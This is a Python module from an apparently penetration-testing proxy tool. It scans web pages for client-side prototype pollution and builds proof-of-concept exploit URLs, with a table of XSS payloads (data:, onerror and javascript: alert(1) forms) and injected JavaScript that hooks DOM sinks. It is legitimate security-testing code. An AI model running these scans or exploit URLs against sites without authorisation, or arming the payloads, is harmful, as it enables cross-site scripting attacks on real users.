# ── mitmagick/protopolluter.py ── part of the MitMagick package (assembled by
# mitmagick/__init__.py, which execs these per-concern files into ONE shared
# namespace in order). Names from earlier files (tk, C, Btn, Text95, scroll_menu,
# divider, tools_rows, guidance_rows, remember_popup_geometry, ProgressPopup,
# warn_unavailable, webdriver, ChromeOptions, _cj_start_driver, _cj_wait_ready,
# SELENIUM_AVAILABLE, dbg*, …) are already defined when this runs; this file is
# NOT meant to import standalone.
#
# Proto-polluter — a DOM-Invader-style client-side prototype-pollution scanner
# and exploit builder, built on MitMagick's own headless-browser engine (the one
# Clickjacker uses). It does three things, each a *headless capture action*
# (navigate a real browser to a crafted URL, run JavaScript, read the result
# back):
#
#   1. Find a SOURCE — load the target with a sentinel property injected through
#      each candidate source + syntax (query string / hash fragment, in
#      `__proto__[x]`, `constructor[prototype][x]` and dotted `__proto__.x`
#      forms) and check whether Object.prototype gained the sentinel. A source
#      that pollutes Object.prototype is a confirmed vector.
#
#   2. Find a GADGET — for a confirmed source, pollute each known gadget property
#      (transport_url, hitCallback, src, html, …) to a unique marker, then watch
#      whether that marker reaches a DOM-XSS sink (script.src, innerHTML,
#      document.write, eval, …) via instrumentation injected BEFORE the page's
#      own scripts (Chrome CDP addScriptToEvaluateOnNewDocument), plus a DOM scan
#      afterwards. A gadget whose marker lands in a sink is exploitable.
#
#   3. EXPLOIT — turn (source syntax × gadget × sink) into a proof-of-concept URL
#      that calls alert(1), e.g. /?__proto__[transport_url]=data:,alert(1); for
#      the script.src sink. Open it through the proxy, or copy it.
#
# The pure logic (URL building, the gadget/sink catalogs, exploit generation, the
# agent JS) is kept in module-level functions/constants so it is unit-testable
# without a browser; only pp_capture() and the pp_scan_* orchestrators drive
# Selenium. CSP that forbids the sink's payload (e.g. no `data:` in script-src)
# can stop the alert from firing — the scan still reports the gadget→sink flow,
# and the log says so.

import json as _pp_json
import re as _pp_re
import threading as _pp_threading
import time as _pp_time
import uuid as _pp_uuid


# ── candidate sources (where the payload rides) × syntaxes (how the key is
# written). DOM Invader reports exactly these vectors for a query/hash source. ──
PP_SOURCE_SYNTAXES = [
    ('query string  __proto__[x]',               'query', 'bracket'),
    ('query string  constructor[prototype][x]',  'query', 'constructor'),
    ('query string  __proto__.x (dotted)',       'query', 'dotted'),
    ('hash fragment __proto__[x]',               'hash',  'bracket'),
    ('hash fragment constructor[prototype][x]',  'hash',  'constructor'),
    ('hash fragment __proto__.x (dotted)',       'hash',  'dotted'),
]

# ── known client-side prototype-pollution gadgets (undefined config properties
# that libraries read and feed into a sink). A pragmatic subset of the canon. ──
PP_GADGETS = [
    'transport_url', 'hitCallback', 'src', 'url', 'html', 'innerHTML',
    'template', 'sequence', 'value', 'data', 'text', 'content', 'href',
    'srcdoc', 'action',
]

# ── sink → (human description, alert(1) payload the gadget is polluted TO for a
# working PoC). The default covers any script-src style sink. ──
PP_SINK_PAYLOADS = {
    'script.src':      ('script src', 'data:,alert(1);'),
    'script[src]':     ('script src attribute', 'data:,alert(1);'),
    'iframe.src':      ('iframe src', 'data:text/html,<script>alert(1)</script>'),
    'iframe[src]':     ('iframe src attribute',
                        'data:text/html,<script>alert(1)</script>'),
    'innerHTML':       ('innerHTML', '<img src=x onerror=alert(1)>'),
    'document.write':  ('document.write', '<img src=x onerror=alert(1)>'),
    'eval':            ('eval', 'alert(1)'),
    'setTimeout':      ('setTimeout(string)', 'alert(1)'),
}
PP_DEFAULT_PAYLOAD = 'data:,alert(1);'


def pp_payload_for_sink(sink):
    """The alert(1) payload value a gadget is polluted to for `sink`'s PoC."""
    entry = PP_SINK_PAYLOADS.get(sink)
    if entry:
        return entry[1]
    # An attribute-style sink we didn't special-case (e.g. 'a[href]'): a
    # javascript: URL fits most href/src sinks that aren't scripts.
    if sink.endswith('[href]') or sink.endswith('.href'):
        return 'javascript:alert(1)'
    return PP_DEFAULT_PAYLOAD


def pp_sink_description(sink):
    """A short human label for `sink` (for the findings list)."""
    entry = PP_SINK_PAYLOADS.get(sink)
    return entry[0] if entry else sink


# ── URL construction ──────────────────────────────────────────────────────────
def pp_pollution_param(prop, value, syntax='bracket', encode=True):
    """One `key=value` pollution parameter in `syntax`:
      bracket      → __proto__[<prop>]=<value>
      constructor  → constructor[prototype][<prop>]=<value>
      dotted       → __proto__.<prop>=<value>
    `value` is percent-encoded when `encode` (off for exploit URLs, so a
    `data:,alert(1);` payload stays readable and matches what a browser accepts)."""
    val = _pp_quote(value, safe='') if encode else value
    if syntax == 'constructor':
        key = 'constructor[prototype][%s]' % prop
    elif syntax == 'dotted':
        key = '__proto__.%s' % prop
    else:
        key = '__proto__[%s]' % prop
    return '%s=%s' % (key, val)


def _pp_quote(s, safe=''):
    """urllib.parse.quote without a module-level import name clash."""
    from urllib.parse import quote
    return quote(s, safe=safe)


def pp_build_pollution_url(base, prop, value, where='query', syntax='bracket',
                           encode=True):
    """`base` with a prototype-pollution parameter appended to its query string
    (`where='query'`) or hash fragment (`where='hash'`). Preserves an existing
    query/fragment and the rest of the URL."""
    base = base or ''
    hpos = base.find('#')
    head = base[:hpos] if hpos != -1 else base
    frag = base[hpos + 1:] if hpos != -1 else ''
    param = pp_pollution_param(prop, value, syntax, encode=encode)
    if where == 'hash':
        frag = (frag + '&' + param) if frag else param
    else:
        head = head + ('&' if '?' in head else '?') + param
    if frag or where == 'hash':
        return head + '#' + frag
    return head


def pp_exploit_url(base, gadget, sink, where='query', syntax='bracket'):
    """A proof-of-concept URL that pollutes `gadget` with `sink`'s alert(1)
    payload — e.g. <base>?__proto__[transport_url]=data:,alert(1); for a
    transport_url→script.src gadget. Payload left un-encoded (readable, and what
    a browser accepts for these sinks)."""
    return pp_build_pollution_url(base, gadget, pp_payload_for_sink(sink),
                                  where=where, syntax=syntax, encode=False)


# ── the instrumentation agent (JavaScript) ─────────────────────────────────────
# Runs BEFORE the page's own scripts (injected via Chrome CDP
# Page.addScriptToEvaluateOnNewDocument). It records alert()/confirm()/prompt()
# calls (suppressing the native dialog so headless Chrome doesn't block), console
# output and page errors into window.__mm, so the result can be read back after
# load. Everything is wrapped so a failure never breaks the page under test.
PP_BASE_AGENT = r"""
(function () {
  try {
    if (window.__mm) { return; }
    var mm = window.__mm = {alerts: [], console: [], errors: [], sinks: []};
    function rec(k, v) { try { mm[k].push(String(v)); } catch (e) {} }
    ['alert', 'confirm', 'prompt'].forEach(function (fn) {
      try {
        window[fn] = function (a) {
          rec('alerts', fn + '(' + (a === undefined ? '' : a) + ')');
          return fn === 'confirm' ? true : (fn === 'prompt' ? '' : undefined);
        };
      } catch (e) {}
    });
    ['log', 'warn', 'error', 'info'].forEach(function (fn) {
      try {
        var orig = console[fn] ? console[fn].bind(console) : function () {};
        console[fn] = function () {
          try { rec('console', Array.prototype.join.call(arguments, ' ')); } catch (e) {}
          return orig.apply(console, arguments);
        };
      } catch (e) {}
    });
    window.addEventListener('error', function (e) {
      rec('errors', (e && (e.message || e.type)) || 'error');
    });
  } catch (e) {}
})();
"""


def pp_sink_agent(marker):
    """Instrumentation that records, into window.__mm.sinks, every DOM-XSS sink
    that receives a value containing `marker` (the string a gadget was polluted
    to). Hooks the script/iframe src setters + setAttribute, innerHTML,
    document.write, eval and setTimeout(string). Injected before page scripts so
    a sink that fires during initial load is still caught."""
    return (r"""
(function () {
  try {
    var MARK = %s;
    function hit(sink, v) {
      try { if (v != null && String(v).indexOf(MARK) !== -1) {
        if (window.__mm && window.__mm.sinks.indexOf(sink) === -1)
          window.__mm.sinks.push(sink);
      } } catch (e) {}
    }
    function hookSrc(proto, label) {
      try {
        var d = Object.getOwnPropertyDescriptor(proto, 'src');
        Object.defineProperty(proto, 'src', {
          configurable: true,
          get: function () { return d && d.get ? d.get.call(this) : ''; },
          set: function (v) { hit(label, v); if (d && d.set) d.set.call(this, v); }
        });
      } catch (e) {}
    }
    if (window.HTMLScriptElement) hookSrc(HTMLScriptElement.prototype, 'script.src');
    if (window.HTMLIFrameElement) hookSrc(HTMLIFrameElement.prototype, 'iframe.src');
    try {
      var osa = Element.prototype.setAttribute;
      Element.prototype.setAttribute = function (n, v) {
        if (/^(src|href|srcdoc|action)$/i.test(n))
          hit((this.tagName || '').toLowerCase() + '[' + String(n).toLowerCase() + ']', v);
        return osa.call(this, n, v);
      };
    } catch (e) {}
    try {
      var ih = Object.getOwnPropertyDescriptor(Element.prototype, 'innerHTML');
      Object.defineProperty(Element.prototype, 'innerHTML', {
        configurable: true,
        get: function () { return ih && ih.get ? ih.get.call(this) : ''; },
        set: function (v) { hit('innerHTML', v); if (ih && ih.set) ih.set.call(this, v); }
      });
    } catch (e) {}
    try {
      var dw = document.write;
      document.write = function (v) { hit('document.write', v); return dw.call(document, v); };
    } catch (e) {}
    try {
      var oe = window.eval;
      window.eval = function (v) { hit('eval', v); return oe(v); };
    } catch (e) {}
    try {
      var ost = window.setTimeout;
      window.setTimeout = function (f) {
        if (typeof f === 'string') hit('setTimeout', f);
        return ost.apply(window, arguments);
      };
    } catch (e) {}
  } catch (e) {}
})();
""" % _pp_json.dumps(marker))


# After-load DOM scan: catch a sink the hooks missed (e.g. an element created
# with the marker already on it). arguments[0] is the marker.
PP_DOM_SCAN_JS = r"""
var MARK = arguments[0], hits = [];
try {
  Array.prototype.forEach.call(document.scripts || [], function (s) {
    if ((s.src || '').indexOf(MARK) !== -1 && hits.indexOf('script.src') === -1)
      hits.push('script.src');
    if ((s.innerHTML || '').indexOf(MARK) !== -1 && hits.indexOf('script.innerHTML') === -1)
      hits.push('script.innerHTML');
  });
  Array.prototype.forEach.call(document.querySelectorAll('[src],[href],[srcdoc],[action]'), function (el) {
    ['src', 'href', 'srcdoc', 'action'].forEach(function (a) {
      var v = el.getAttribute(a);
      if (v && v.indexOf(MARK) !== -1) {
        var key = el.tagName.toLowerCase() + '[' + a + ']';
        if (hits.indexOf(key) === -1) hits.push(key);
      }
    });
  });
} catch (e) {}
return hits;
"""


# ── the headless capture engine (the shared "headless capture action") ─────────
def pp_capture(url, *, marker=None, readback_js=None, settle_ms=700,
               timeout=20, log=None):
    """Navigate a headless browser to `url`, run instrumentation, and read the
    result back. Returns a dict:
        ok, error, url, final_url, title,
        alerts[], console[], errors[], sinks[],   (from window.__mm)
        readback,                                  (result of readback_js, if given)
        dom                                        (final serialized DOM)
    The base agent (alert/console/error hooks) always runs; `marker` adds the
    sink-recording agent for a gadget scan. Chrome is preferred (its CDP injects
    the agent before the page's own scripts); Firefox falls back to injecting
    after load (pre-DOMContentLoaded sinks/alerts may be missed). Runs on a worker
    thread. Raises RuntimeError when no headless browser is available."""
    if not globals().get('SELENIUM_AVAILABLE'):
        raise RuntimeError('Selenium is not installed — cannot render the page.')
    res = {'ok': False, 'error': None, 'url': url, 'final_url': url, 'title': '',
           'alerts': [], 'console': [], 'errors': [], 'sinks': [],
           'readback': None, 'dom': ''}
    preamble = PP_BASE_AGENT + (pp_sink_agent(marker) if marker else '')
    driver, is_chrome = _cj_start_driver(log)
    try:
        try:
            driver.set_page_load_timeout(timeout)
        except Exception:
            pass
        injected = False
        if is_chrome:
            try:
                driver.execute_cdp_cmd('Page.addScriptToEvaluateOnNewDocument',
                                       {'source': preamble})
                injected = True
            except Exception:
                dbg_warn('proto-polluter: CDP inject failed; late inject',
                         cat='protopp')
        try:
            driver.get(url)
        except Exception as e:
            if log:
                log('page load reported: %s (reading anyway)' % e, tag='warn')
        if not injected:
            try:
                driver.execute_script(preamble)
            except Exception:
                dbg_exc('proto-polluter: late agent inject failed', cat='protopp')
        _cj_wait_ready(driver)
        if settle_ms:
            _pp_time.sleep(settle_ms / 1000.0)
        for key, js in (('final_url', 'return document.location.href'),
                        ('title', 'return document.title')):
            try:
                res[key] = driver.execute_script(js) or res[key]
            except Exception:
                pass
        try:
            mm = driver.execute_script('return window.__mm || null') or {}
            for k in ('alerts', 'console', 'errors', 'sinks'):
                res[k] = list(mm.get(k) or [])
        except Exception:
            dbg_exc('proto-polluter: __mm readback failed', cat='protopp')
        if marker:
            try:
                for s in (driver.execute_script(PP_DOM_SCAN_JS, marker) or []):
                    if s not in res['sinks']:
                        res['sinks'].append(s)
            except Exception:
                dbg_exc('proto-polluter: DOM scan failed', cat='protopp')
        if readback_js:
            try:
                res['readback'] = driver.execute_script(readback_js)
            except Exception:
                dbg_exc('proto-polluter: readback_js failed', cat='protopp')
        try:
            res['dom'] = driver.execute_script(
                'return document.documentElement.outerHTML') or ''
        except Exception:
            pass
        res['ok'] = True
    finally:
        try:
            driver.quit()
        except Exception:
            dbg_exc('proto-polluter: driver quit failed', cat='protopp')
    return res


# ── scan orchestration ─────────────────────────────────────────────────────────
def _pp_token():
    """A short unique token so one scan's sentinels can't collide with another's
    (or with a real page property)."""
    return _pp_uuid.uuid4().hex[:8]


def pp_scan_sources(base, log=None, token=None):
    """Load `base` once per candidate source+syntax with a sentinel property
    injected, and return the confirmed pollution vectors (those that landed the
    sentinel on Object.prototype). Each: {label, where, syntax, url}."""
    token = token or _pp_token()
    prop = 'mmpp' + token
    val = 'mmval' + token
    readback = ('return (Object.prototype[%s] === undefined) ? null : '
                'String(Object.prototype[%s]);'
                % (_pp_json.dumps(prop), _pp_json.dumps(prop)))
    found = []
    for label, where, syntax in PP_SOURCE_SYNTAXES:
        url = pp_build_pollution_url(base, prop, val, where, syntax)
        if log:
            log('probing %s …' % label)
        try:
            res = pp_capture(url, readback_js=readback, settle_ms=400, log=None)
        except Exception as e:
            if log:
                log('  probe failed: %s' % e, tag='warn')
            continue
        if res.get('readback') == val:
            found.append({'label': label, 'where': where, 'syntax': syntax,
                          'url': url})
            if log:
                log('  POLLUTED Object.prototype via %s' % label, tag='ok')
    return found


def pp_scan_gadgets(base, where='query', syntax='bracket', gadgets=None,
                    log=None, token=None):
    """For a confirmed source (`where`+`syntax`), pollute each gadget to a unique
    marker and report those whose marker reached a DOM-XSS sink. Each finding:
    {gadget, sink, description, where, syntax, exploit}."""
    token = token or _pp_token()
    findings = []
    for g in (gadgets or PP_GADGETS):
        marker = 'mmgdt%s%s' % (token, _pp_re.sub(r'[^A-Za-z0-9]', '', g))
        url = pp_build_pollution_url(base, g, marker, where, syntax)
        if log:
            log('testing gadget %s …' % g)
        try:
            res = pp_capture(url, marker=marker, settle_ms=600, log=None)
        except Exception as e:
            if log:
                log('  gadget test failed: %s' % e, tag='warn')
            continue
        for sink in dict.fromkeys(res.get('sinks') or []):
            findings.append({
                'gadget': g, 'sink': sink, 'description': pp_sink_description(sink),
                'where': where, 'syntax': syntax,
                'exploit': pp_exploit_url(base, g, sink, where, syntax),
            })
            if log:
                log('  GADGET %s reaches %s' % (g, sink), tag='ok')
    return findings


# ── the dialog ─────────────────────────────────────────────────────────────────
class ProtoPolluterDialog(tk.Toplevel):
    """DOM-Invader-style prototype-pollution scanner + exploit builder.

    Top: the target URL. Buttons run the headless capture actions — Scan sources
    (find where Object.prototype can be polluted), then Scan gadgets (find which
    polluted property reaches a sink). The sources and gadget→sink findings fill
    two lists; selecting a finding fills the Exploit URL box, which Open launches
    through the proxy and Copy puts on the clipboard. A log pane narrates each
    headless load."""

    def __init__(self, parent, node=None, on_save=None):
        super().__init__(parent, bg=C['bg'])
        self.node = node
        self._on_save = on_save          # unused (produces no node); kept uniform
        self.title('Proto-polluter')
        self.configure(bg=C['bg'])
        self.geometry('900x620')
        self.minsize(640, 460)
        remember_popup_geometry(self, 'ProtoPolluterDialog')

        self._sources = []               # confirmed vectors (parallel to src list)
        self._findings = []              # gadget→sink findings (parallel to find list)
        self._busy = False

        url = ''
        if node is not None:
            url = getattr(node, 'req_url', '') or getattr(node, 'url', '') or ''
        self.target_var = tk.StringVar(value=url)
        self.exploit_var = tk.StringVar(value='')

        self._build()
        self.bind('<Escape>', lambda _e=None: self._on_escape())

    # ── UI ──
    def _build(self):
        top = tk.Frame(self, bg=C['bg'])
        top.pack(fill='x', padx=6, pady=(6, 0))
        self._opt_btn = scroll_menu(top, 'Options', self._options_items, width=10)
        self._opt_btn.pack(side='right', padx=(8, 0))
        tk.Label(top, text='Proto-polluter', bg=C['bg'],
                 font=C['font_b']).pack(side='left')

        urow = tk.Frame(self, bg=C['bg'])
        urow.pack(fill='x', padx=8, pady=(6, 2))
        tk.Label(urow, text='Target URL:', bg=C['bg'],
                 font=C['font']).pack(side='left')
        ent = tk.Entry(urow, textvariable=self.target_var, font=C['mono'],
                       bg=C['window'], fg=C['black'], relief='sunken', bd=2,
                       insertbackground=C['black'])
        ent.pack(side='left', fill='x', expand=True, padx=(6, 0))

        brow = tk.Frame(self, bg=C['bg'])
        brow.pack(fill='x', padx=8, pady=(2, 4))
        self._src_btn = Btn(brow, text='Scan sources',
                            command=self._scan_sources, bg=C['go_bg'],
                            fg=C['action_fg'])
        self._src_btn.pack(side='left')
        self._gad_btn = Btn(brow, text='Scan for gadgets',
                            command=self._scan_gadgets, state='disabled')
        self._gad_btn.pack(side='left', padx=(6, 0))
        attach_tooltip(self._gad_btn, 'Enabled once a pollution source is found. '
                                      'Uses the first (or selected) source.')

        mid = tk.Frame(self, bg=C['bg'])
        mid.pack(fill='both', expand=True, padx=8, pady=(0, 4))
        mid.columnconfigure(0, weight=1, uniform='c')
        mid.columnconfigure(1, weight=1, uniform='c')
        mid.rowconfigure(1, weight=1)

        tk.Label(mid, text='Pollution sources', bg=C['bg'],
                 font=C['font']).grid(row=0, column=0, sticky='w')
        tk.Label(mid, text='Gadgets → sinks', bg=C['bg'],
                 font=C['font']).grid(row=0, column=1, sticky='w')
        self._src_list = tk.Listbox(mid, font=C['mono'], bg=C['window'],
                                    fg=C['black'], relief='sunken', bd=2,
                                    exportselection=False, activestyle='none')
        self._src_list.grid(row=1, column=0, sticky='nsew', padx=(0, 3))
        self._src_list.bind('<<ListboxSelect>>', lambda _e: self._src_selected())
        self._find_list = tk.Listbox(mid, font=C['mono'], bg=C['window'],
                                     fg=C['black'], relief='sunken', bd=2,
                                     exportselection=False, activestyle='none')
        self._find_list.grid(row=1, column=1, sticky='nsew', padx=(3, 0))
        self._find_list.bind('<<ListboxSelect>>',
                             lambda _e: self._find_selected())

        xrow = tk.Frame(self, bg=C['bg'])
        xrow.pack(fill='x', padx=8, pady=(2, 2))
        tk.Label(xrow, text='Exploit URL:', bg=C['bg'],
                 font=C['font']).pack(side='left')
        self._xent = tk.Entry(xrow, textvariable=self.exploit_var, font=C['mono'],
                              bg=C['window'], fg=C['black'], relief='sunken', bd=2,
                              insertbackground=C['black'])
        self._xent.pack(side='left', fill='x', expand=True, padx=(6, 6))
        Btn(xrow, text='Open', command=self._open_exploit).pack(side='left')
        Btn(xrow, text='Copy', command=self._copy_exploit).pack(side='left',
                                                                padx=(6, 0))

        tk.Label(self, text='Log', bg=C['bg'], font=C['font']).pack(
            anchor='w', padx=8)
        self._log = Text95(self, height=7)
        self._log.pack(fill='both', expand=False, padx=8, pady=(0, 8))
        bind_rightclick_menu(self._log, self._opt_btn.open_menu)

    def _options_items(self):
        items = [(divider('Scan'), None),
                 ('Scan sources', self._scan_sources),
                 ('Scan for gadgets', self._scan_gadgets),
                 ('Clear log', self._clear_log)]
        items += tools_rows(lambda: [self._log], self)
        items += guidance_rows()
        return items

    # ── logging (UI thread) ──
    def _log_line(self, msg, tag=None):
        try:
            self._log.insert('end', msg + '\n')
            self._log.see('end')
        except tk.TclError:
            pass

    def _clear_log(self):
        try:
            self._log.delete('1.0', 'end')
        except tk.TclError:
            pass

    def _ui(self, fn):
        try:
            self.after(0, fn)
        except Exception:
            pass

    # ── scans (worker threads) ──
    def _scan_sources(self):
        if self._busy:
            return
        base = self.target_var.get().strip()
        if not base:
            warn_unavailable(self, 'Proto-polluter', 'Enter a target URL first.')
            return
        self._set_busy(True)
        self._src_list.delete(0, 'end')
        self._sources = []
        pp = ProgressPopup(self, title='Proto-polluter — scanning sources',
                           expected_steps=len(PP_SOURCE_SYNTAXES) + 1)

        def work():
            try:
                found = pp_scan_sources(
                    base, log=lambda m, tag=None: self._ui(
                        lambda: (self._log_line(m, tag), pp.log(m, tag=tag))))
            except Exception as e:
                self._ui(lambda: (pp.fail(e), self._log_line(
                    'Scan failed: %s' % e, 'err'), self._set_busy(False)))
                return
            self._ui(lambda: self._sources_done(found, pp))

        _pp_threading.Thread(target=work, daemon=True).start()

    def _sources_done(self, found, pp):
        self._sources = found
        for s in found:
            self._src_list.insert('end', s['label'])
        if found:
            self._src_list.selection_set(0)
            self._gad_btn.config(state='normal')
            pp.finish(ok=True, msg='Found %d source(s).' % len(found))
        else:
            self._log_line('No prototype-pollution source found.', 'warn')
            pp.finish(ok=True, msg='No source found.')
        self._set_busy(False)

    def _scan_gadgets(self):
        if self._busy:
            return
        if not self._sources:
            warn_unavailable(self, 'Proto-polluter',
                             'Find a pollution source first (Scan sources).')
            return
        base = self.target_var.get().strip()
        src = self._current_source()
        self._set_busy(True)
        self._find_list.delete(0, 'end')
        self._findings = []
        pp = ProgressPopup(self, title='Proto-polluter — scanning gadgets',
                           expected_steps=len(PP_GADGETS) + 1)
        self._log_line('Scanning gadgets via %s …' % src['label'])

        def work():
            try:
                found = pp_scan_gadgets(
                    base, where=src['where'], syntax=src['syntax'],
                    log=lambda m, tag=None: self._ui(
                        lambda: (self._log_line(m, tag), pp.log(m, tag=tag))))
            except Exception as e:
                self._ui(lambda: (pp.fail(e), self._log_line(
                    'Scan failed: %s' % e, 'err'), self._set_busy(False)))
                return
            self._ui(lambda: self._gadgets_done(found, pp))

        _pp_threading.Thread(target=work, daemon=True).start()

    def _gadgets_done(self, found, pp):
        self._findings = found
        for f in found:
            self._find_list.insert('end', '%s → %s' % (f['gadget'], f['sink']))
        if found:
            self._find_list.selection_set(0)
            self._find_selected()
            pp.finish(ok=True, msg='Found %d gadget(s).' % len(found))
        else:
            self._log_line('No exploitable gadget found.', 'warn')
            pp.finish(ok=True, msg='No gadget found.')
        self._set_busy(False)

    # ── selection + exploit ──
    def _current_source(self):
        sel = self._src_list.curselection()
        i = sel[0] if sel else 0
        return self._sources[i] if 0 <= i < len(self._sources) else self._sources[0]

    def _src_selected(self):
        if self._sources:
            self._gad_btn.config(state='normal')

    def _find_selected(self):
        sel = self._find_list.curselection()
        if not sel:
            return
        i = sel[0]
        if 0 <= i < len(self._findings):
            self.exploit_var.set(self._findings[i]['exploit'])

    def _open_exploit(self):
        url = self.exploit_var.get().strip()
        if not url:
            warn_unavailable(self, 'Proto-polluter',
                             'No exploit URL yet — run the scans first.')
            return
        app = globals().get('_LIVE_APP')
        opener = getattr(app, '_open_url_in_browser', None) if app else None
        if opener is not None:
            opener(url)
            self._log_line('Opened exploit through the proxy.', 'ok')
            return
        try:
            import webbrowser
            webbrowser.open(url)
            self._log_line('Opened exploit in the default browser.', 'ok')
        except Exception as e:
            warn_unavailable(self, 'Proto-polluter', 'Could not open a browser:\n%s' % e)

    def _copy_exploit(self):
        url = self.exploit_var.get().strip()
        if not url:
            return
        try:
            self.clipboard_clear()
            self.clipboard_append(url)
            self._log_line('Exploit URL copied to clipboard.', 'ok')
        except tk.TclError:
            pass

    def _set_busy(self, busy):
        self._busy = busy
        state = 'disabled' if busy else 'normal'
        try:
            self._src_btn.config(state=state)
            self._gad_btn.config(
                state='disabled' if (busy or not self._sources) else 'normal')
        except tk.TclError:
            pass

    def _on_escape(self):
        w = self.focus_get()
        if isinstance(w, (tk.Entry, tk.Listbox, tk.Text)):
            try:
                self.focus_set()
            except tk.TclError:
                pass
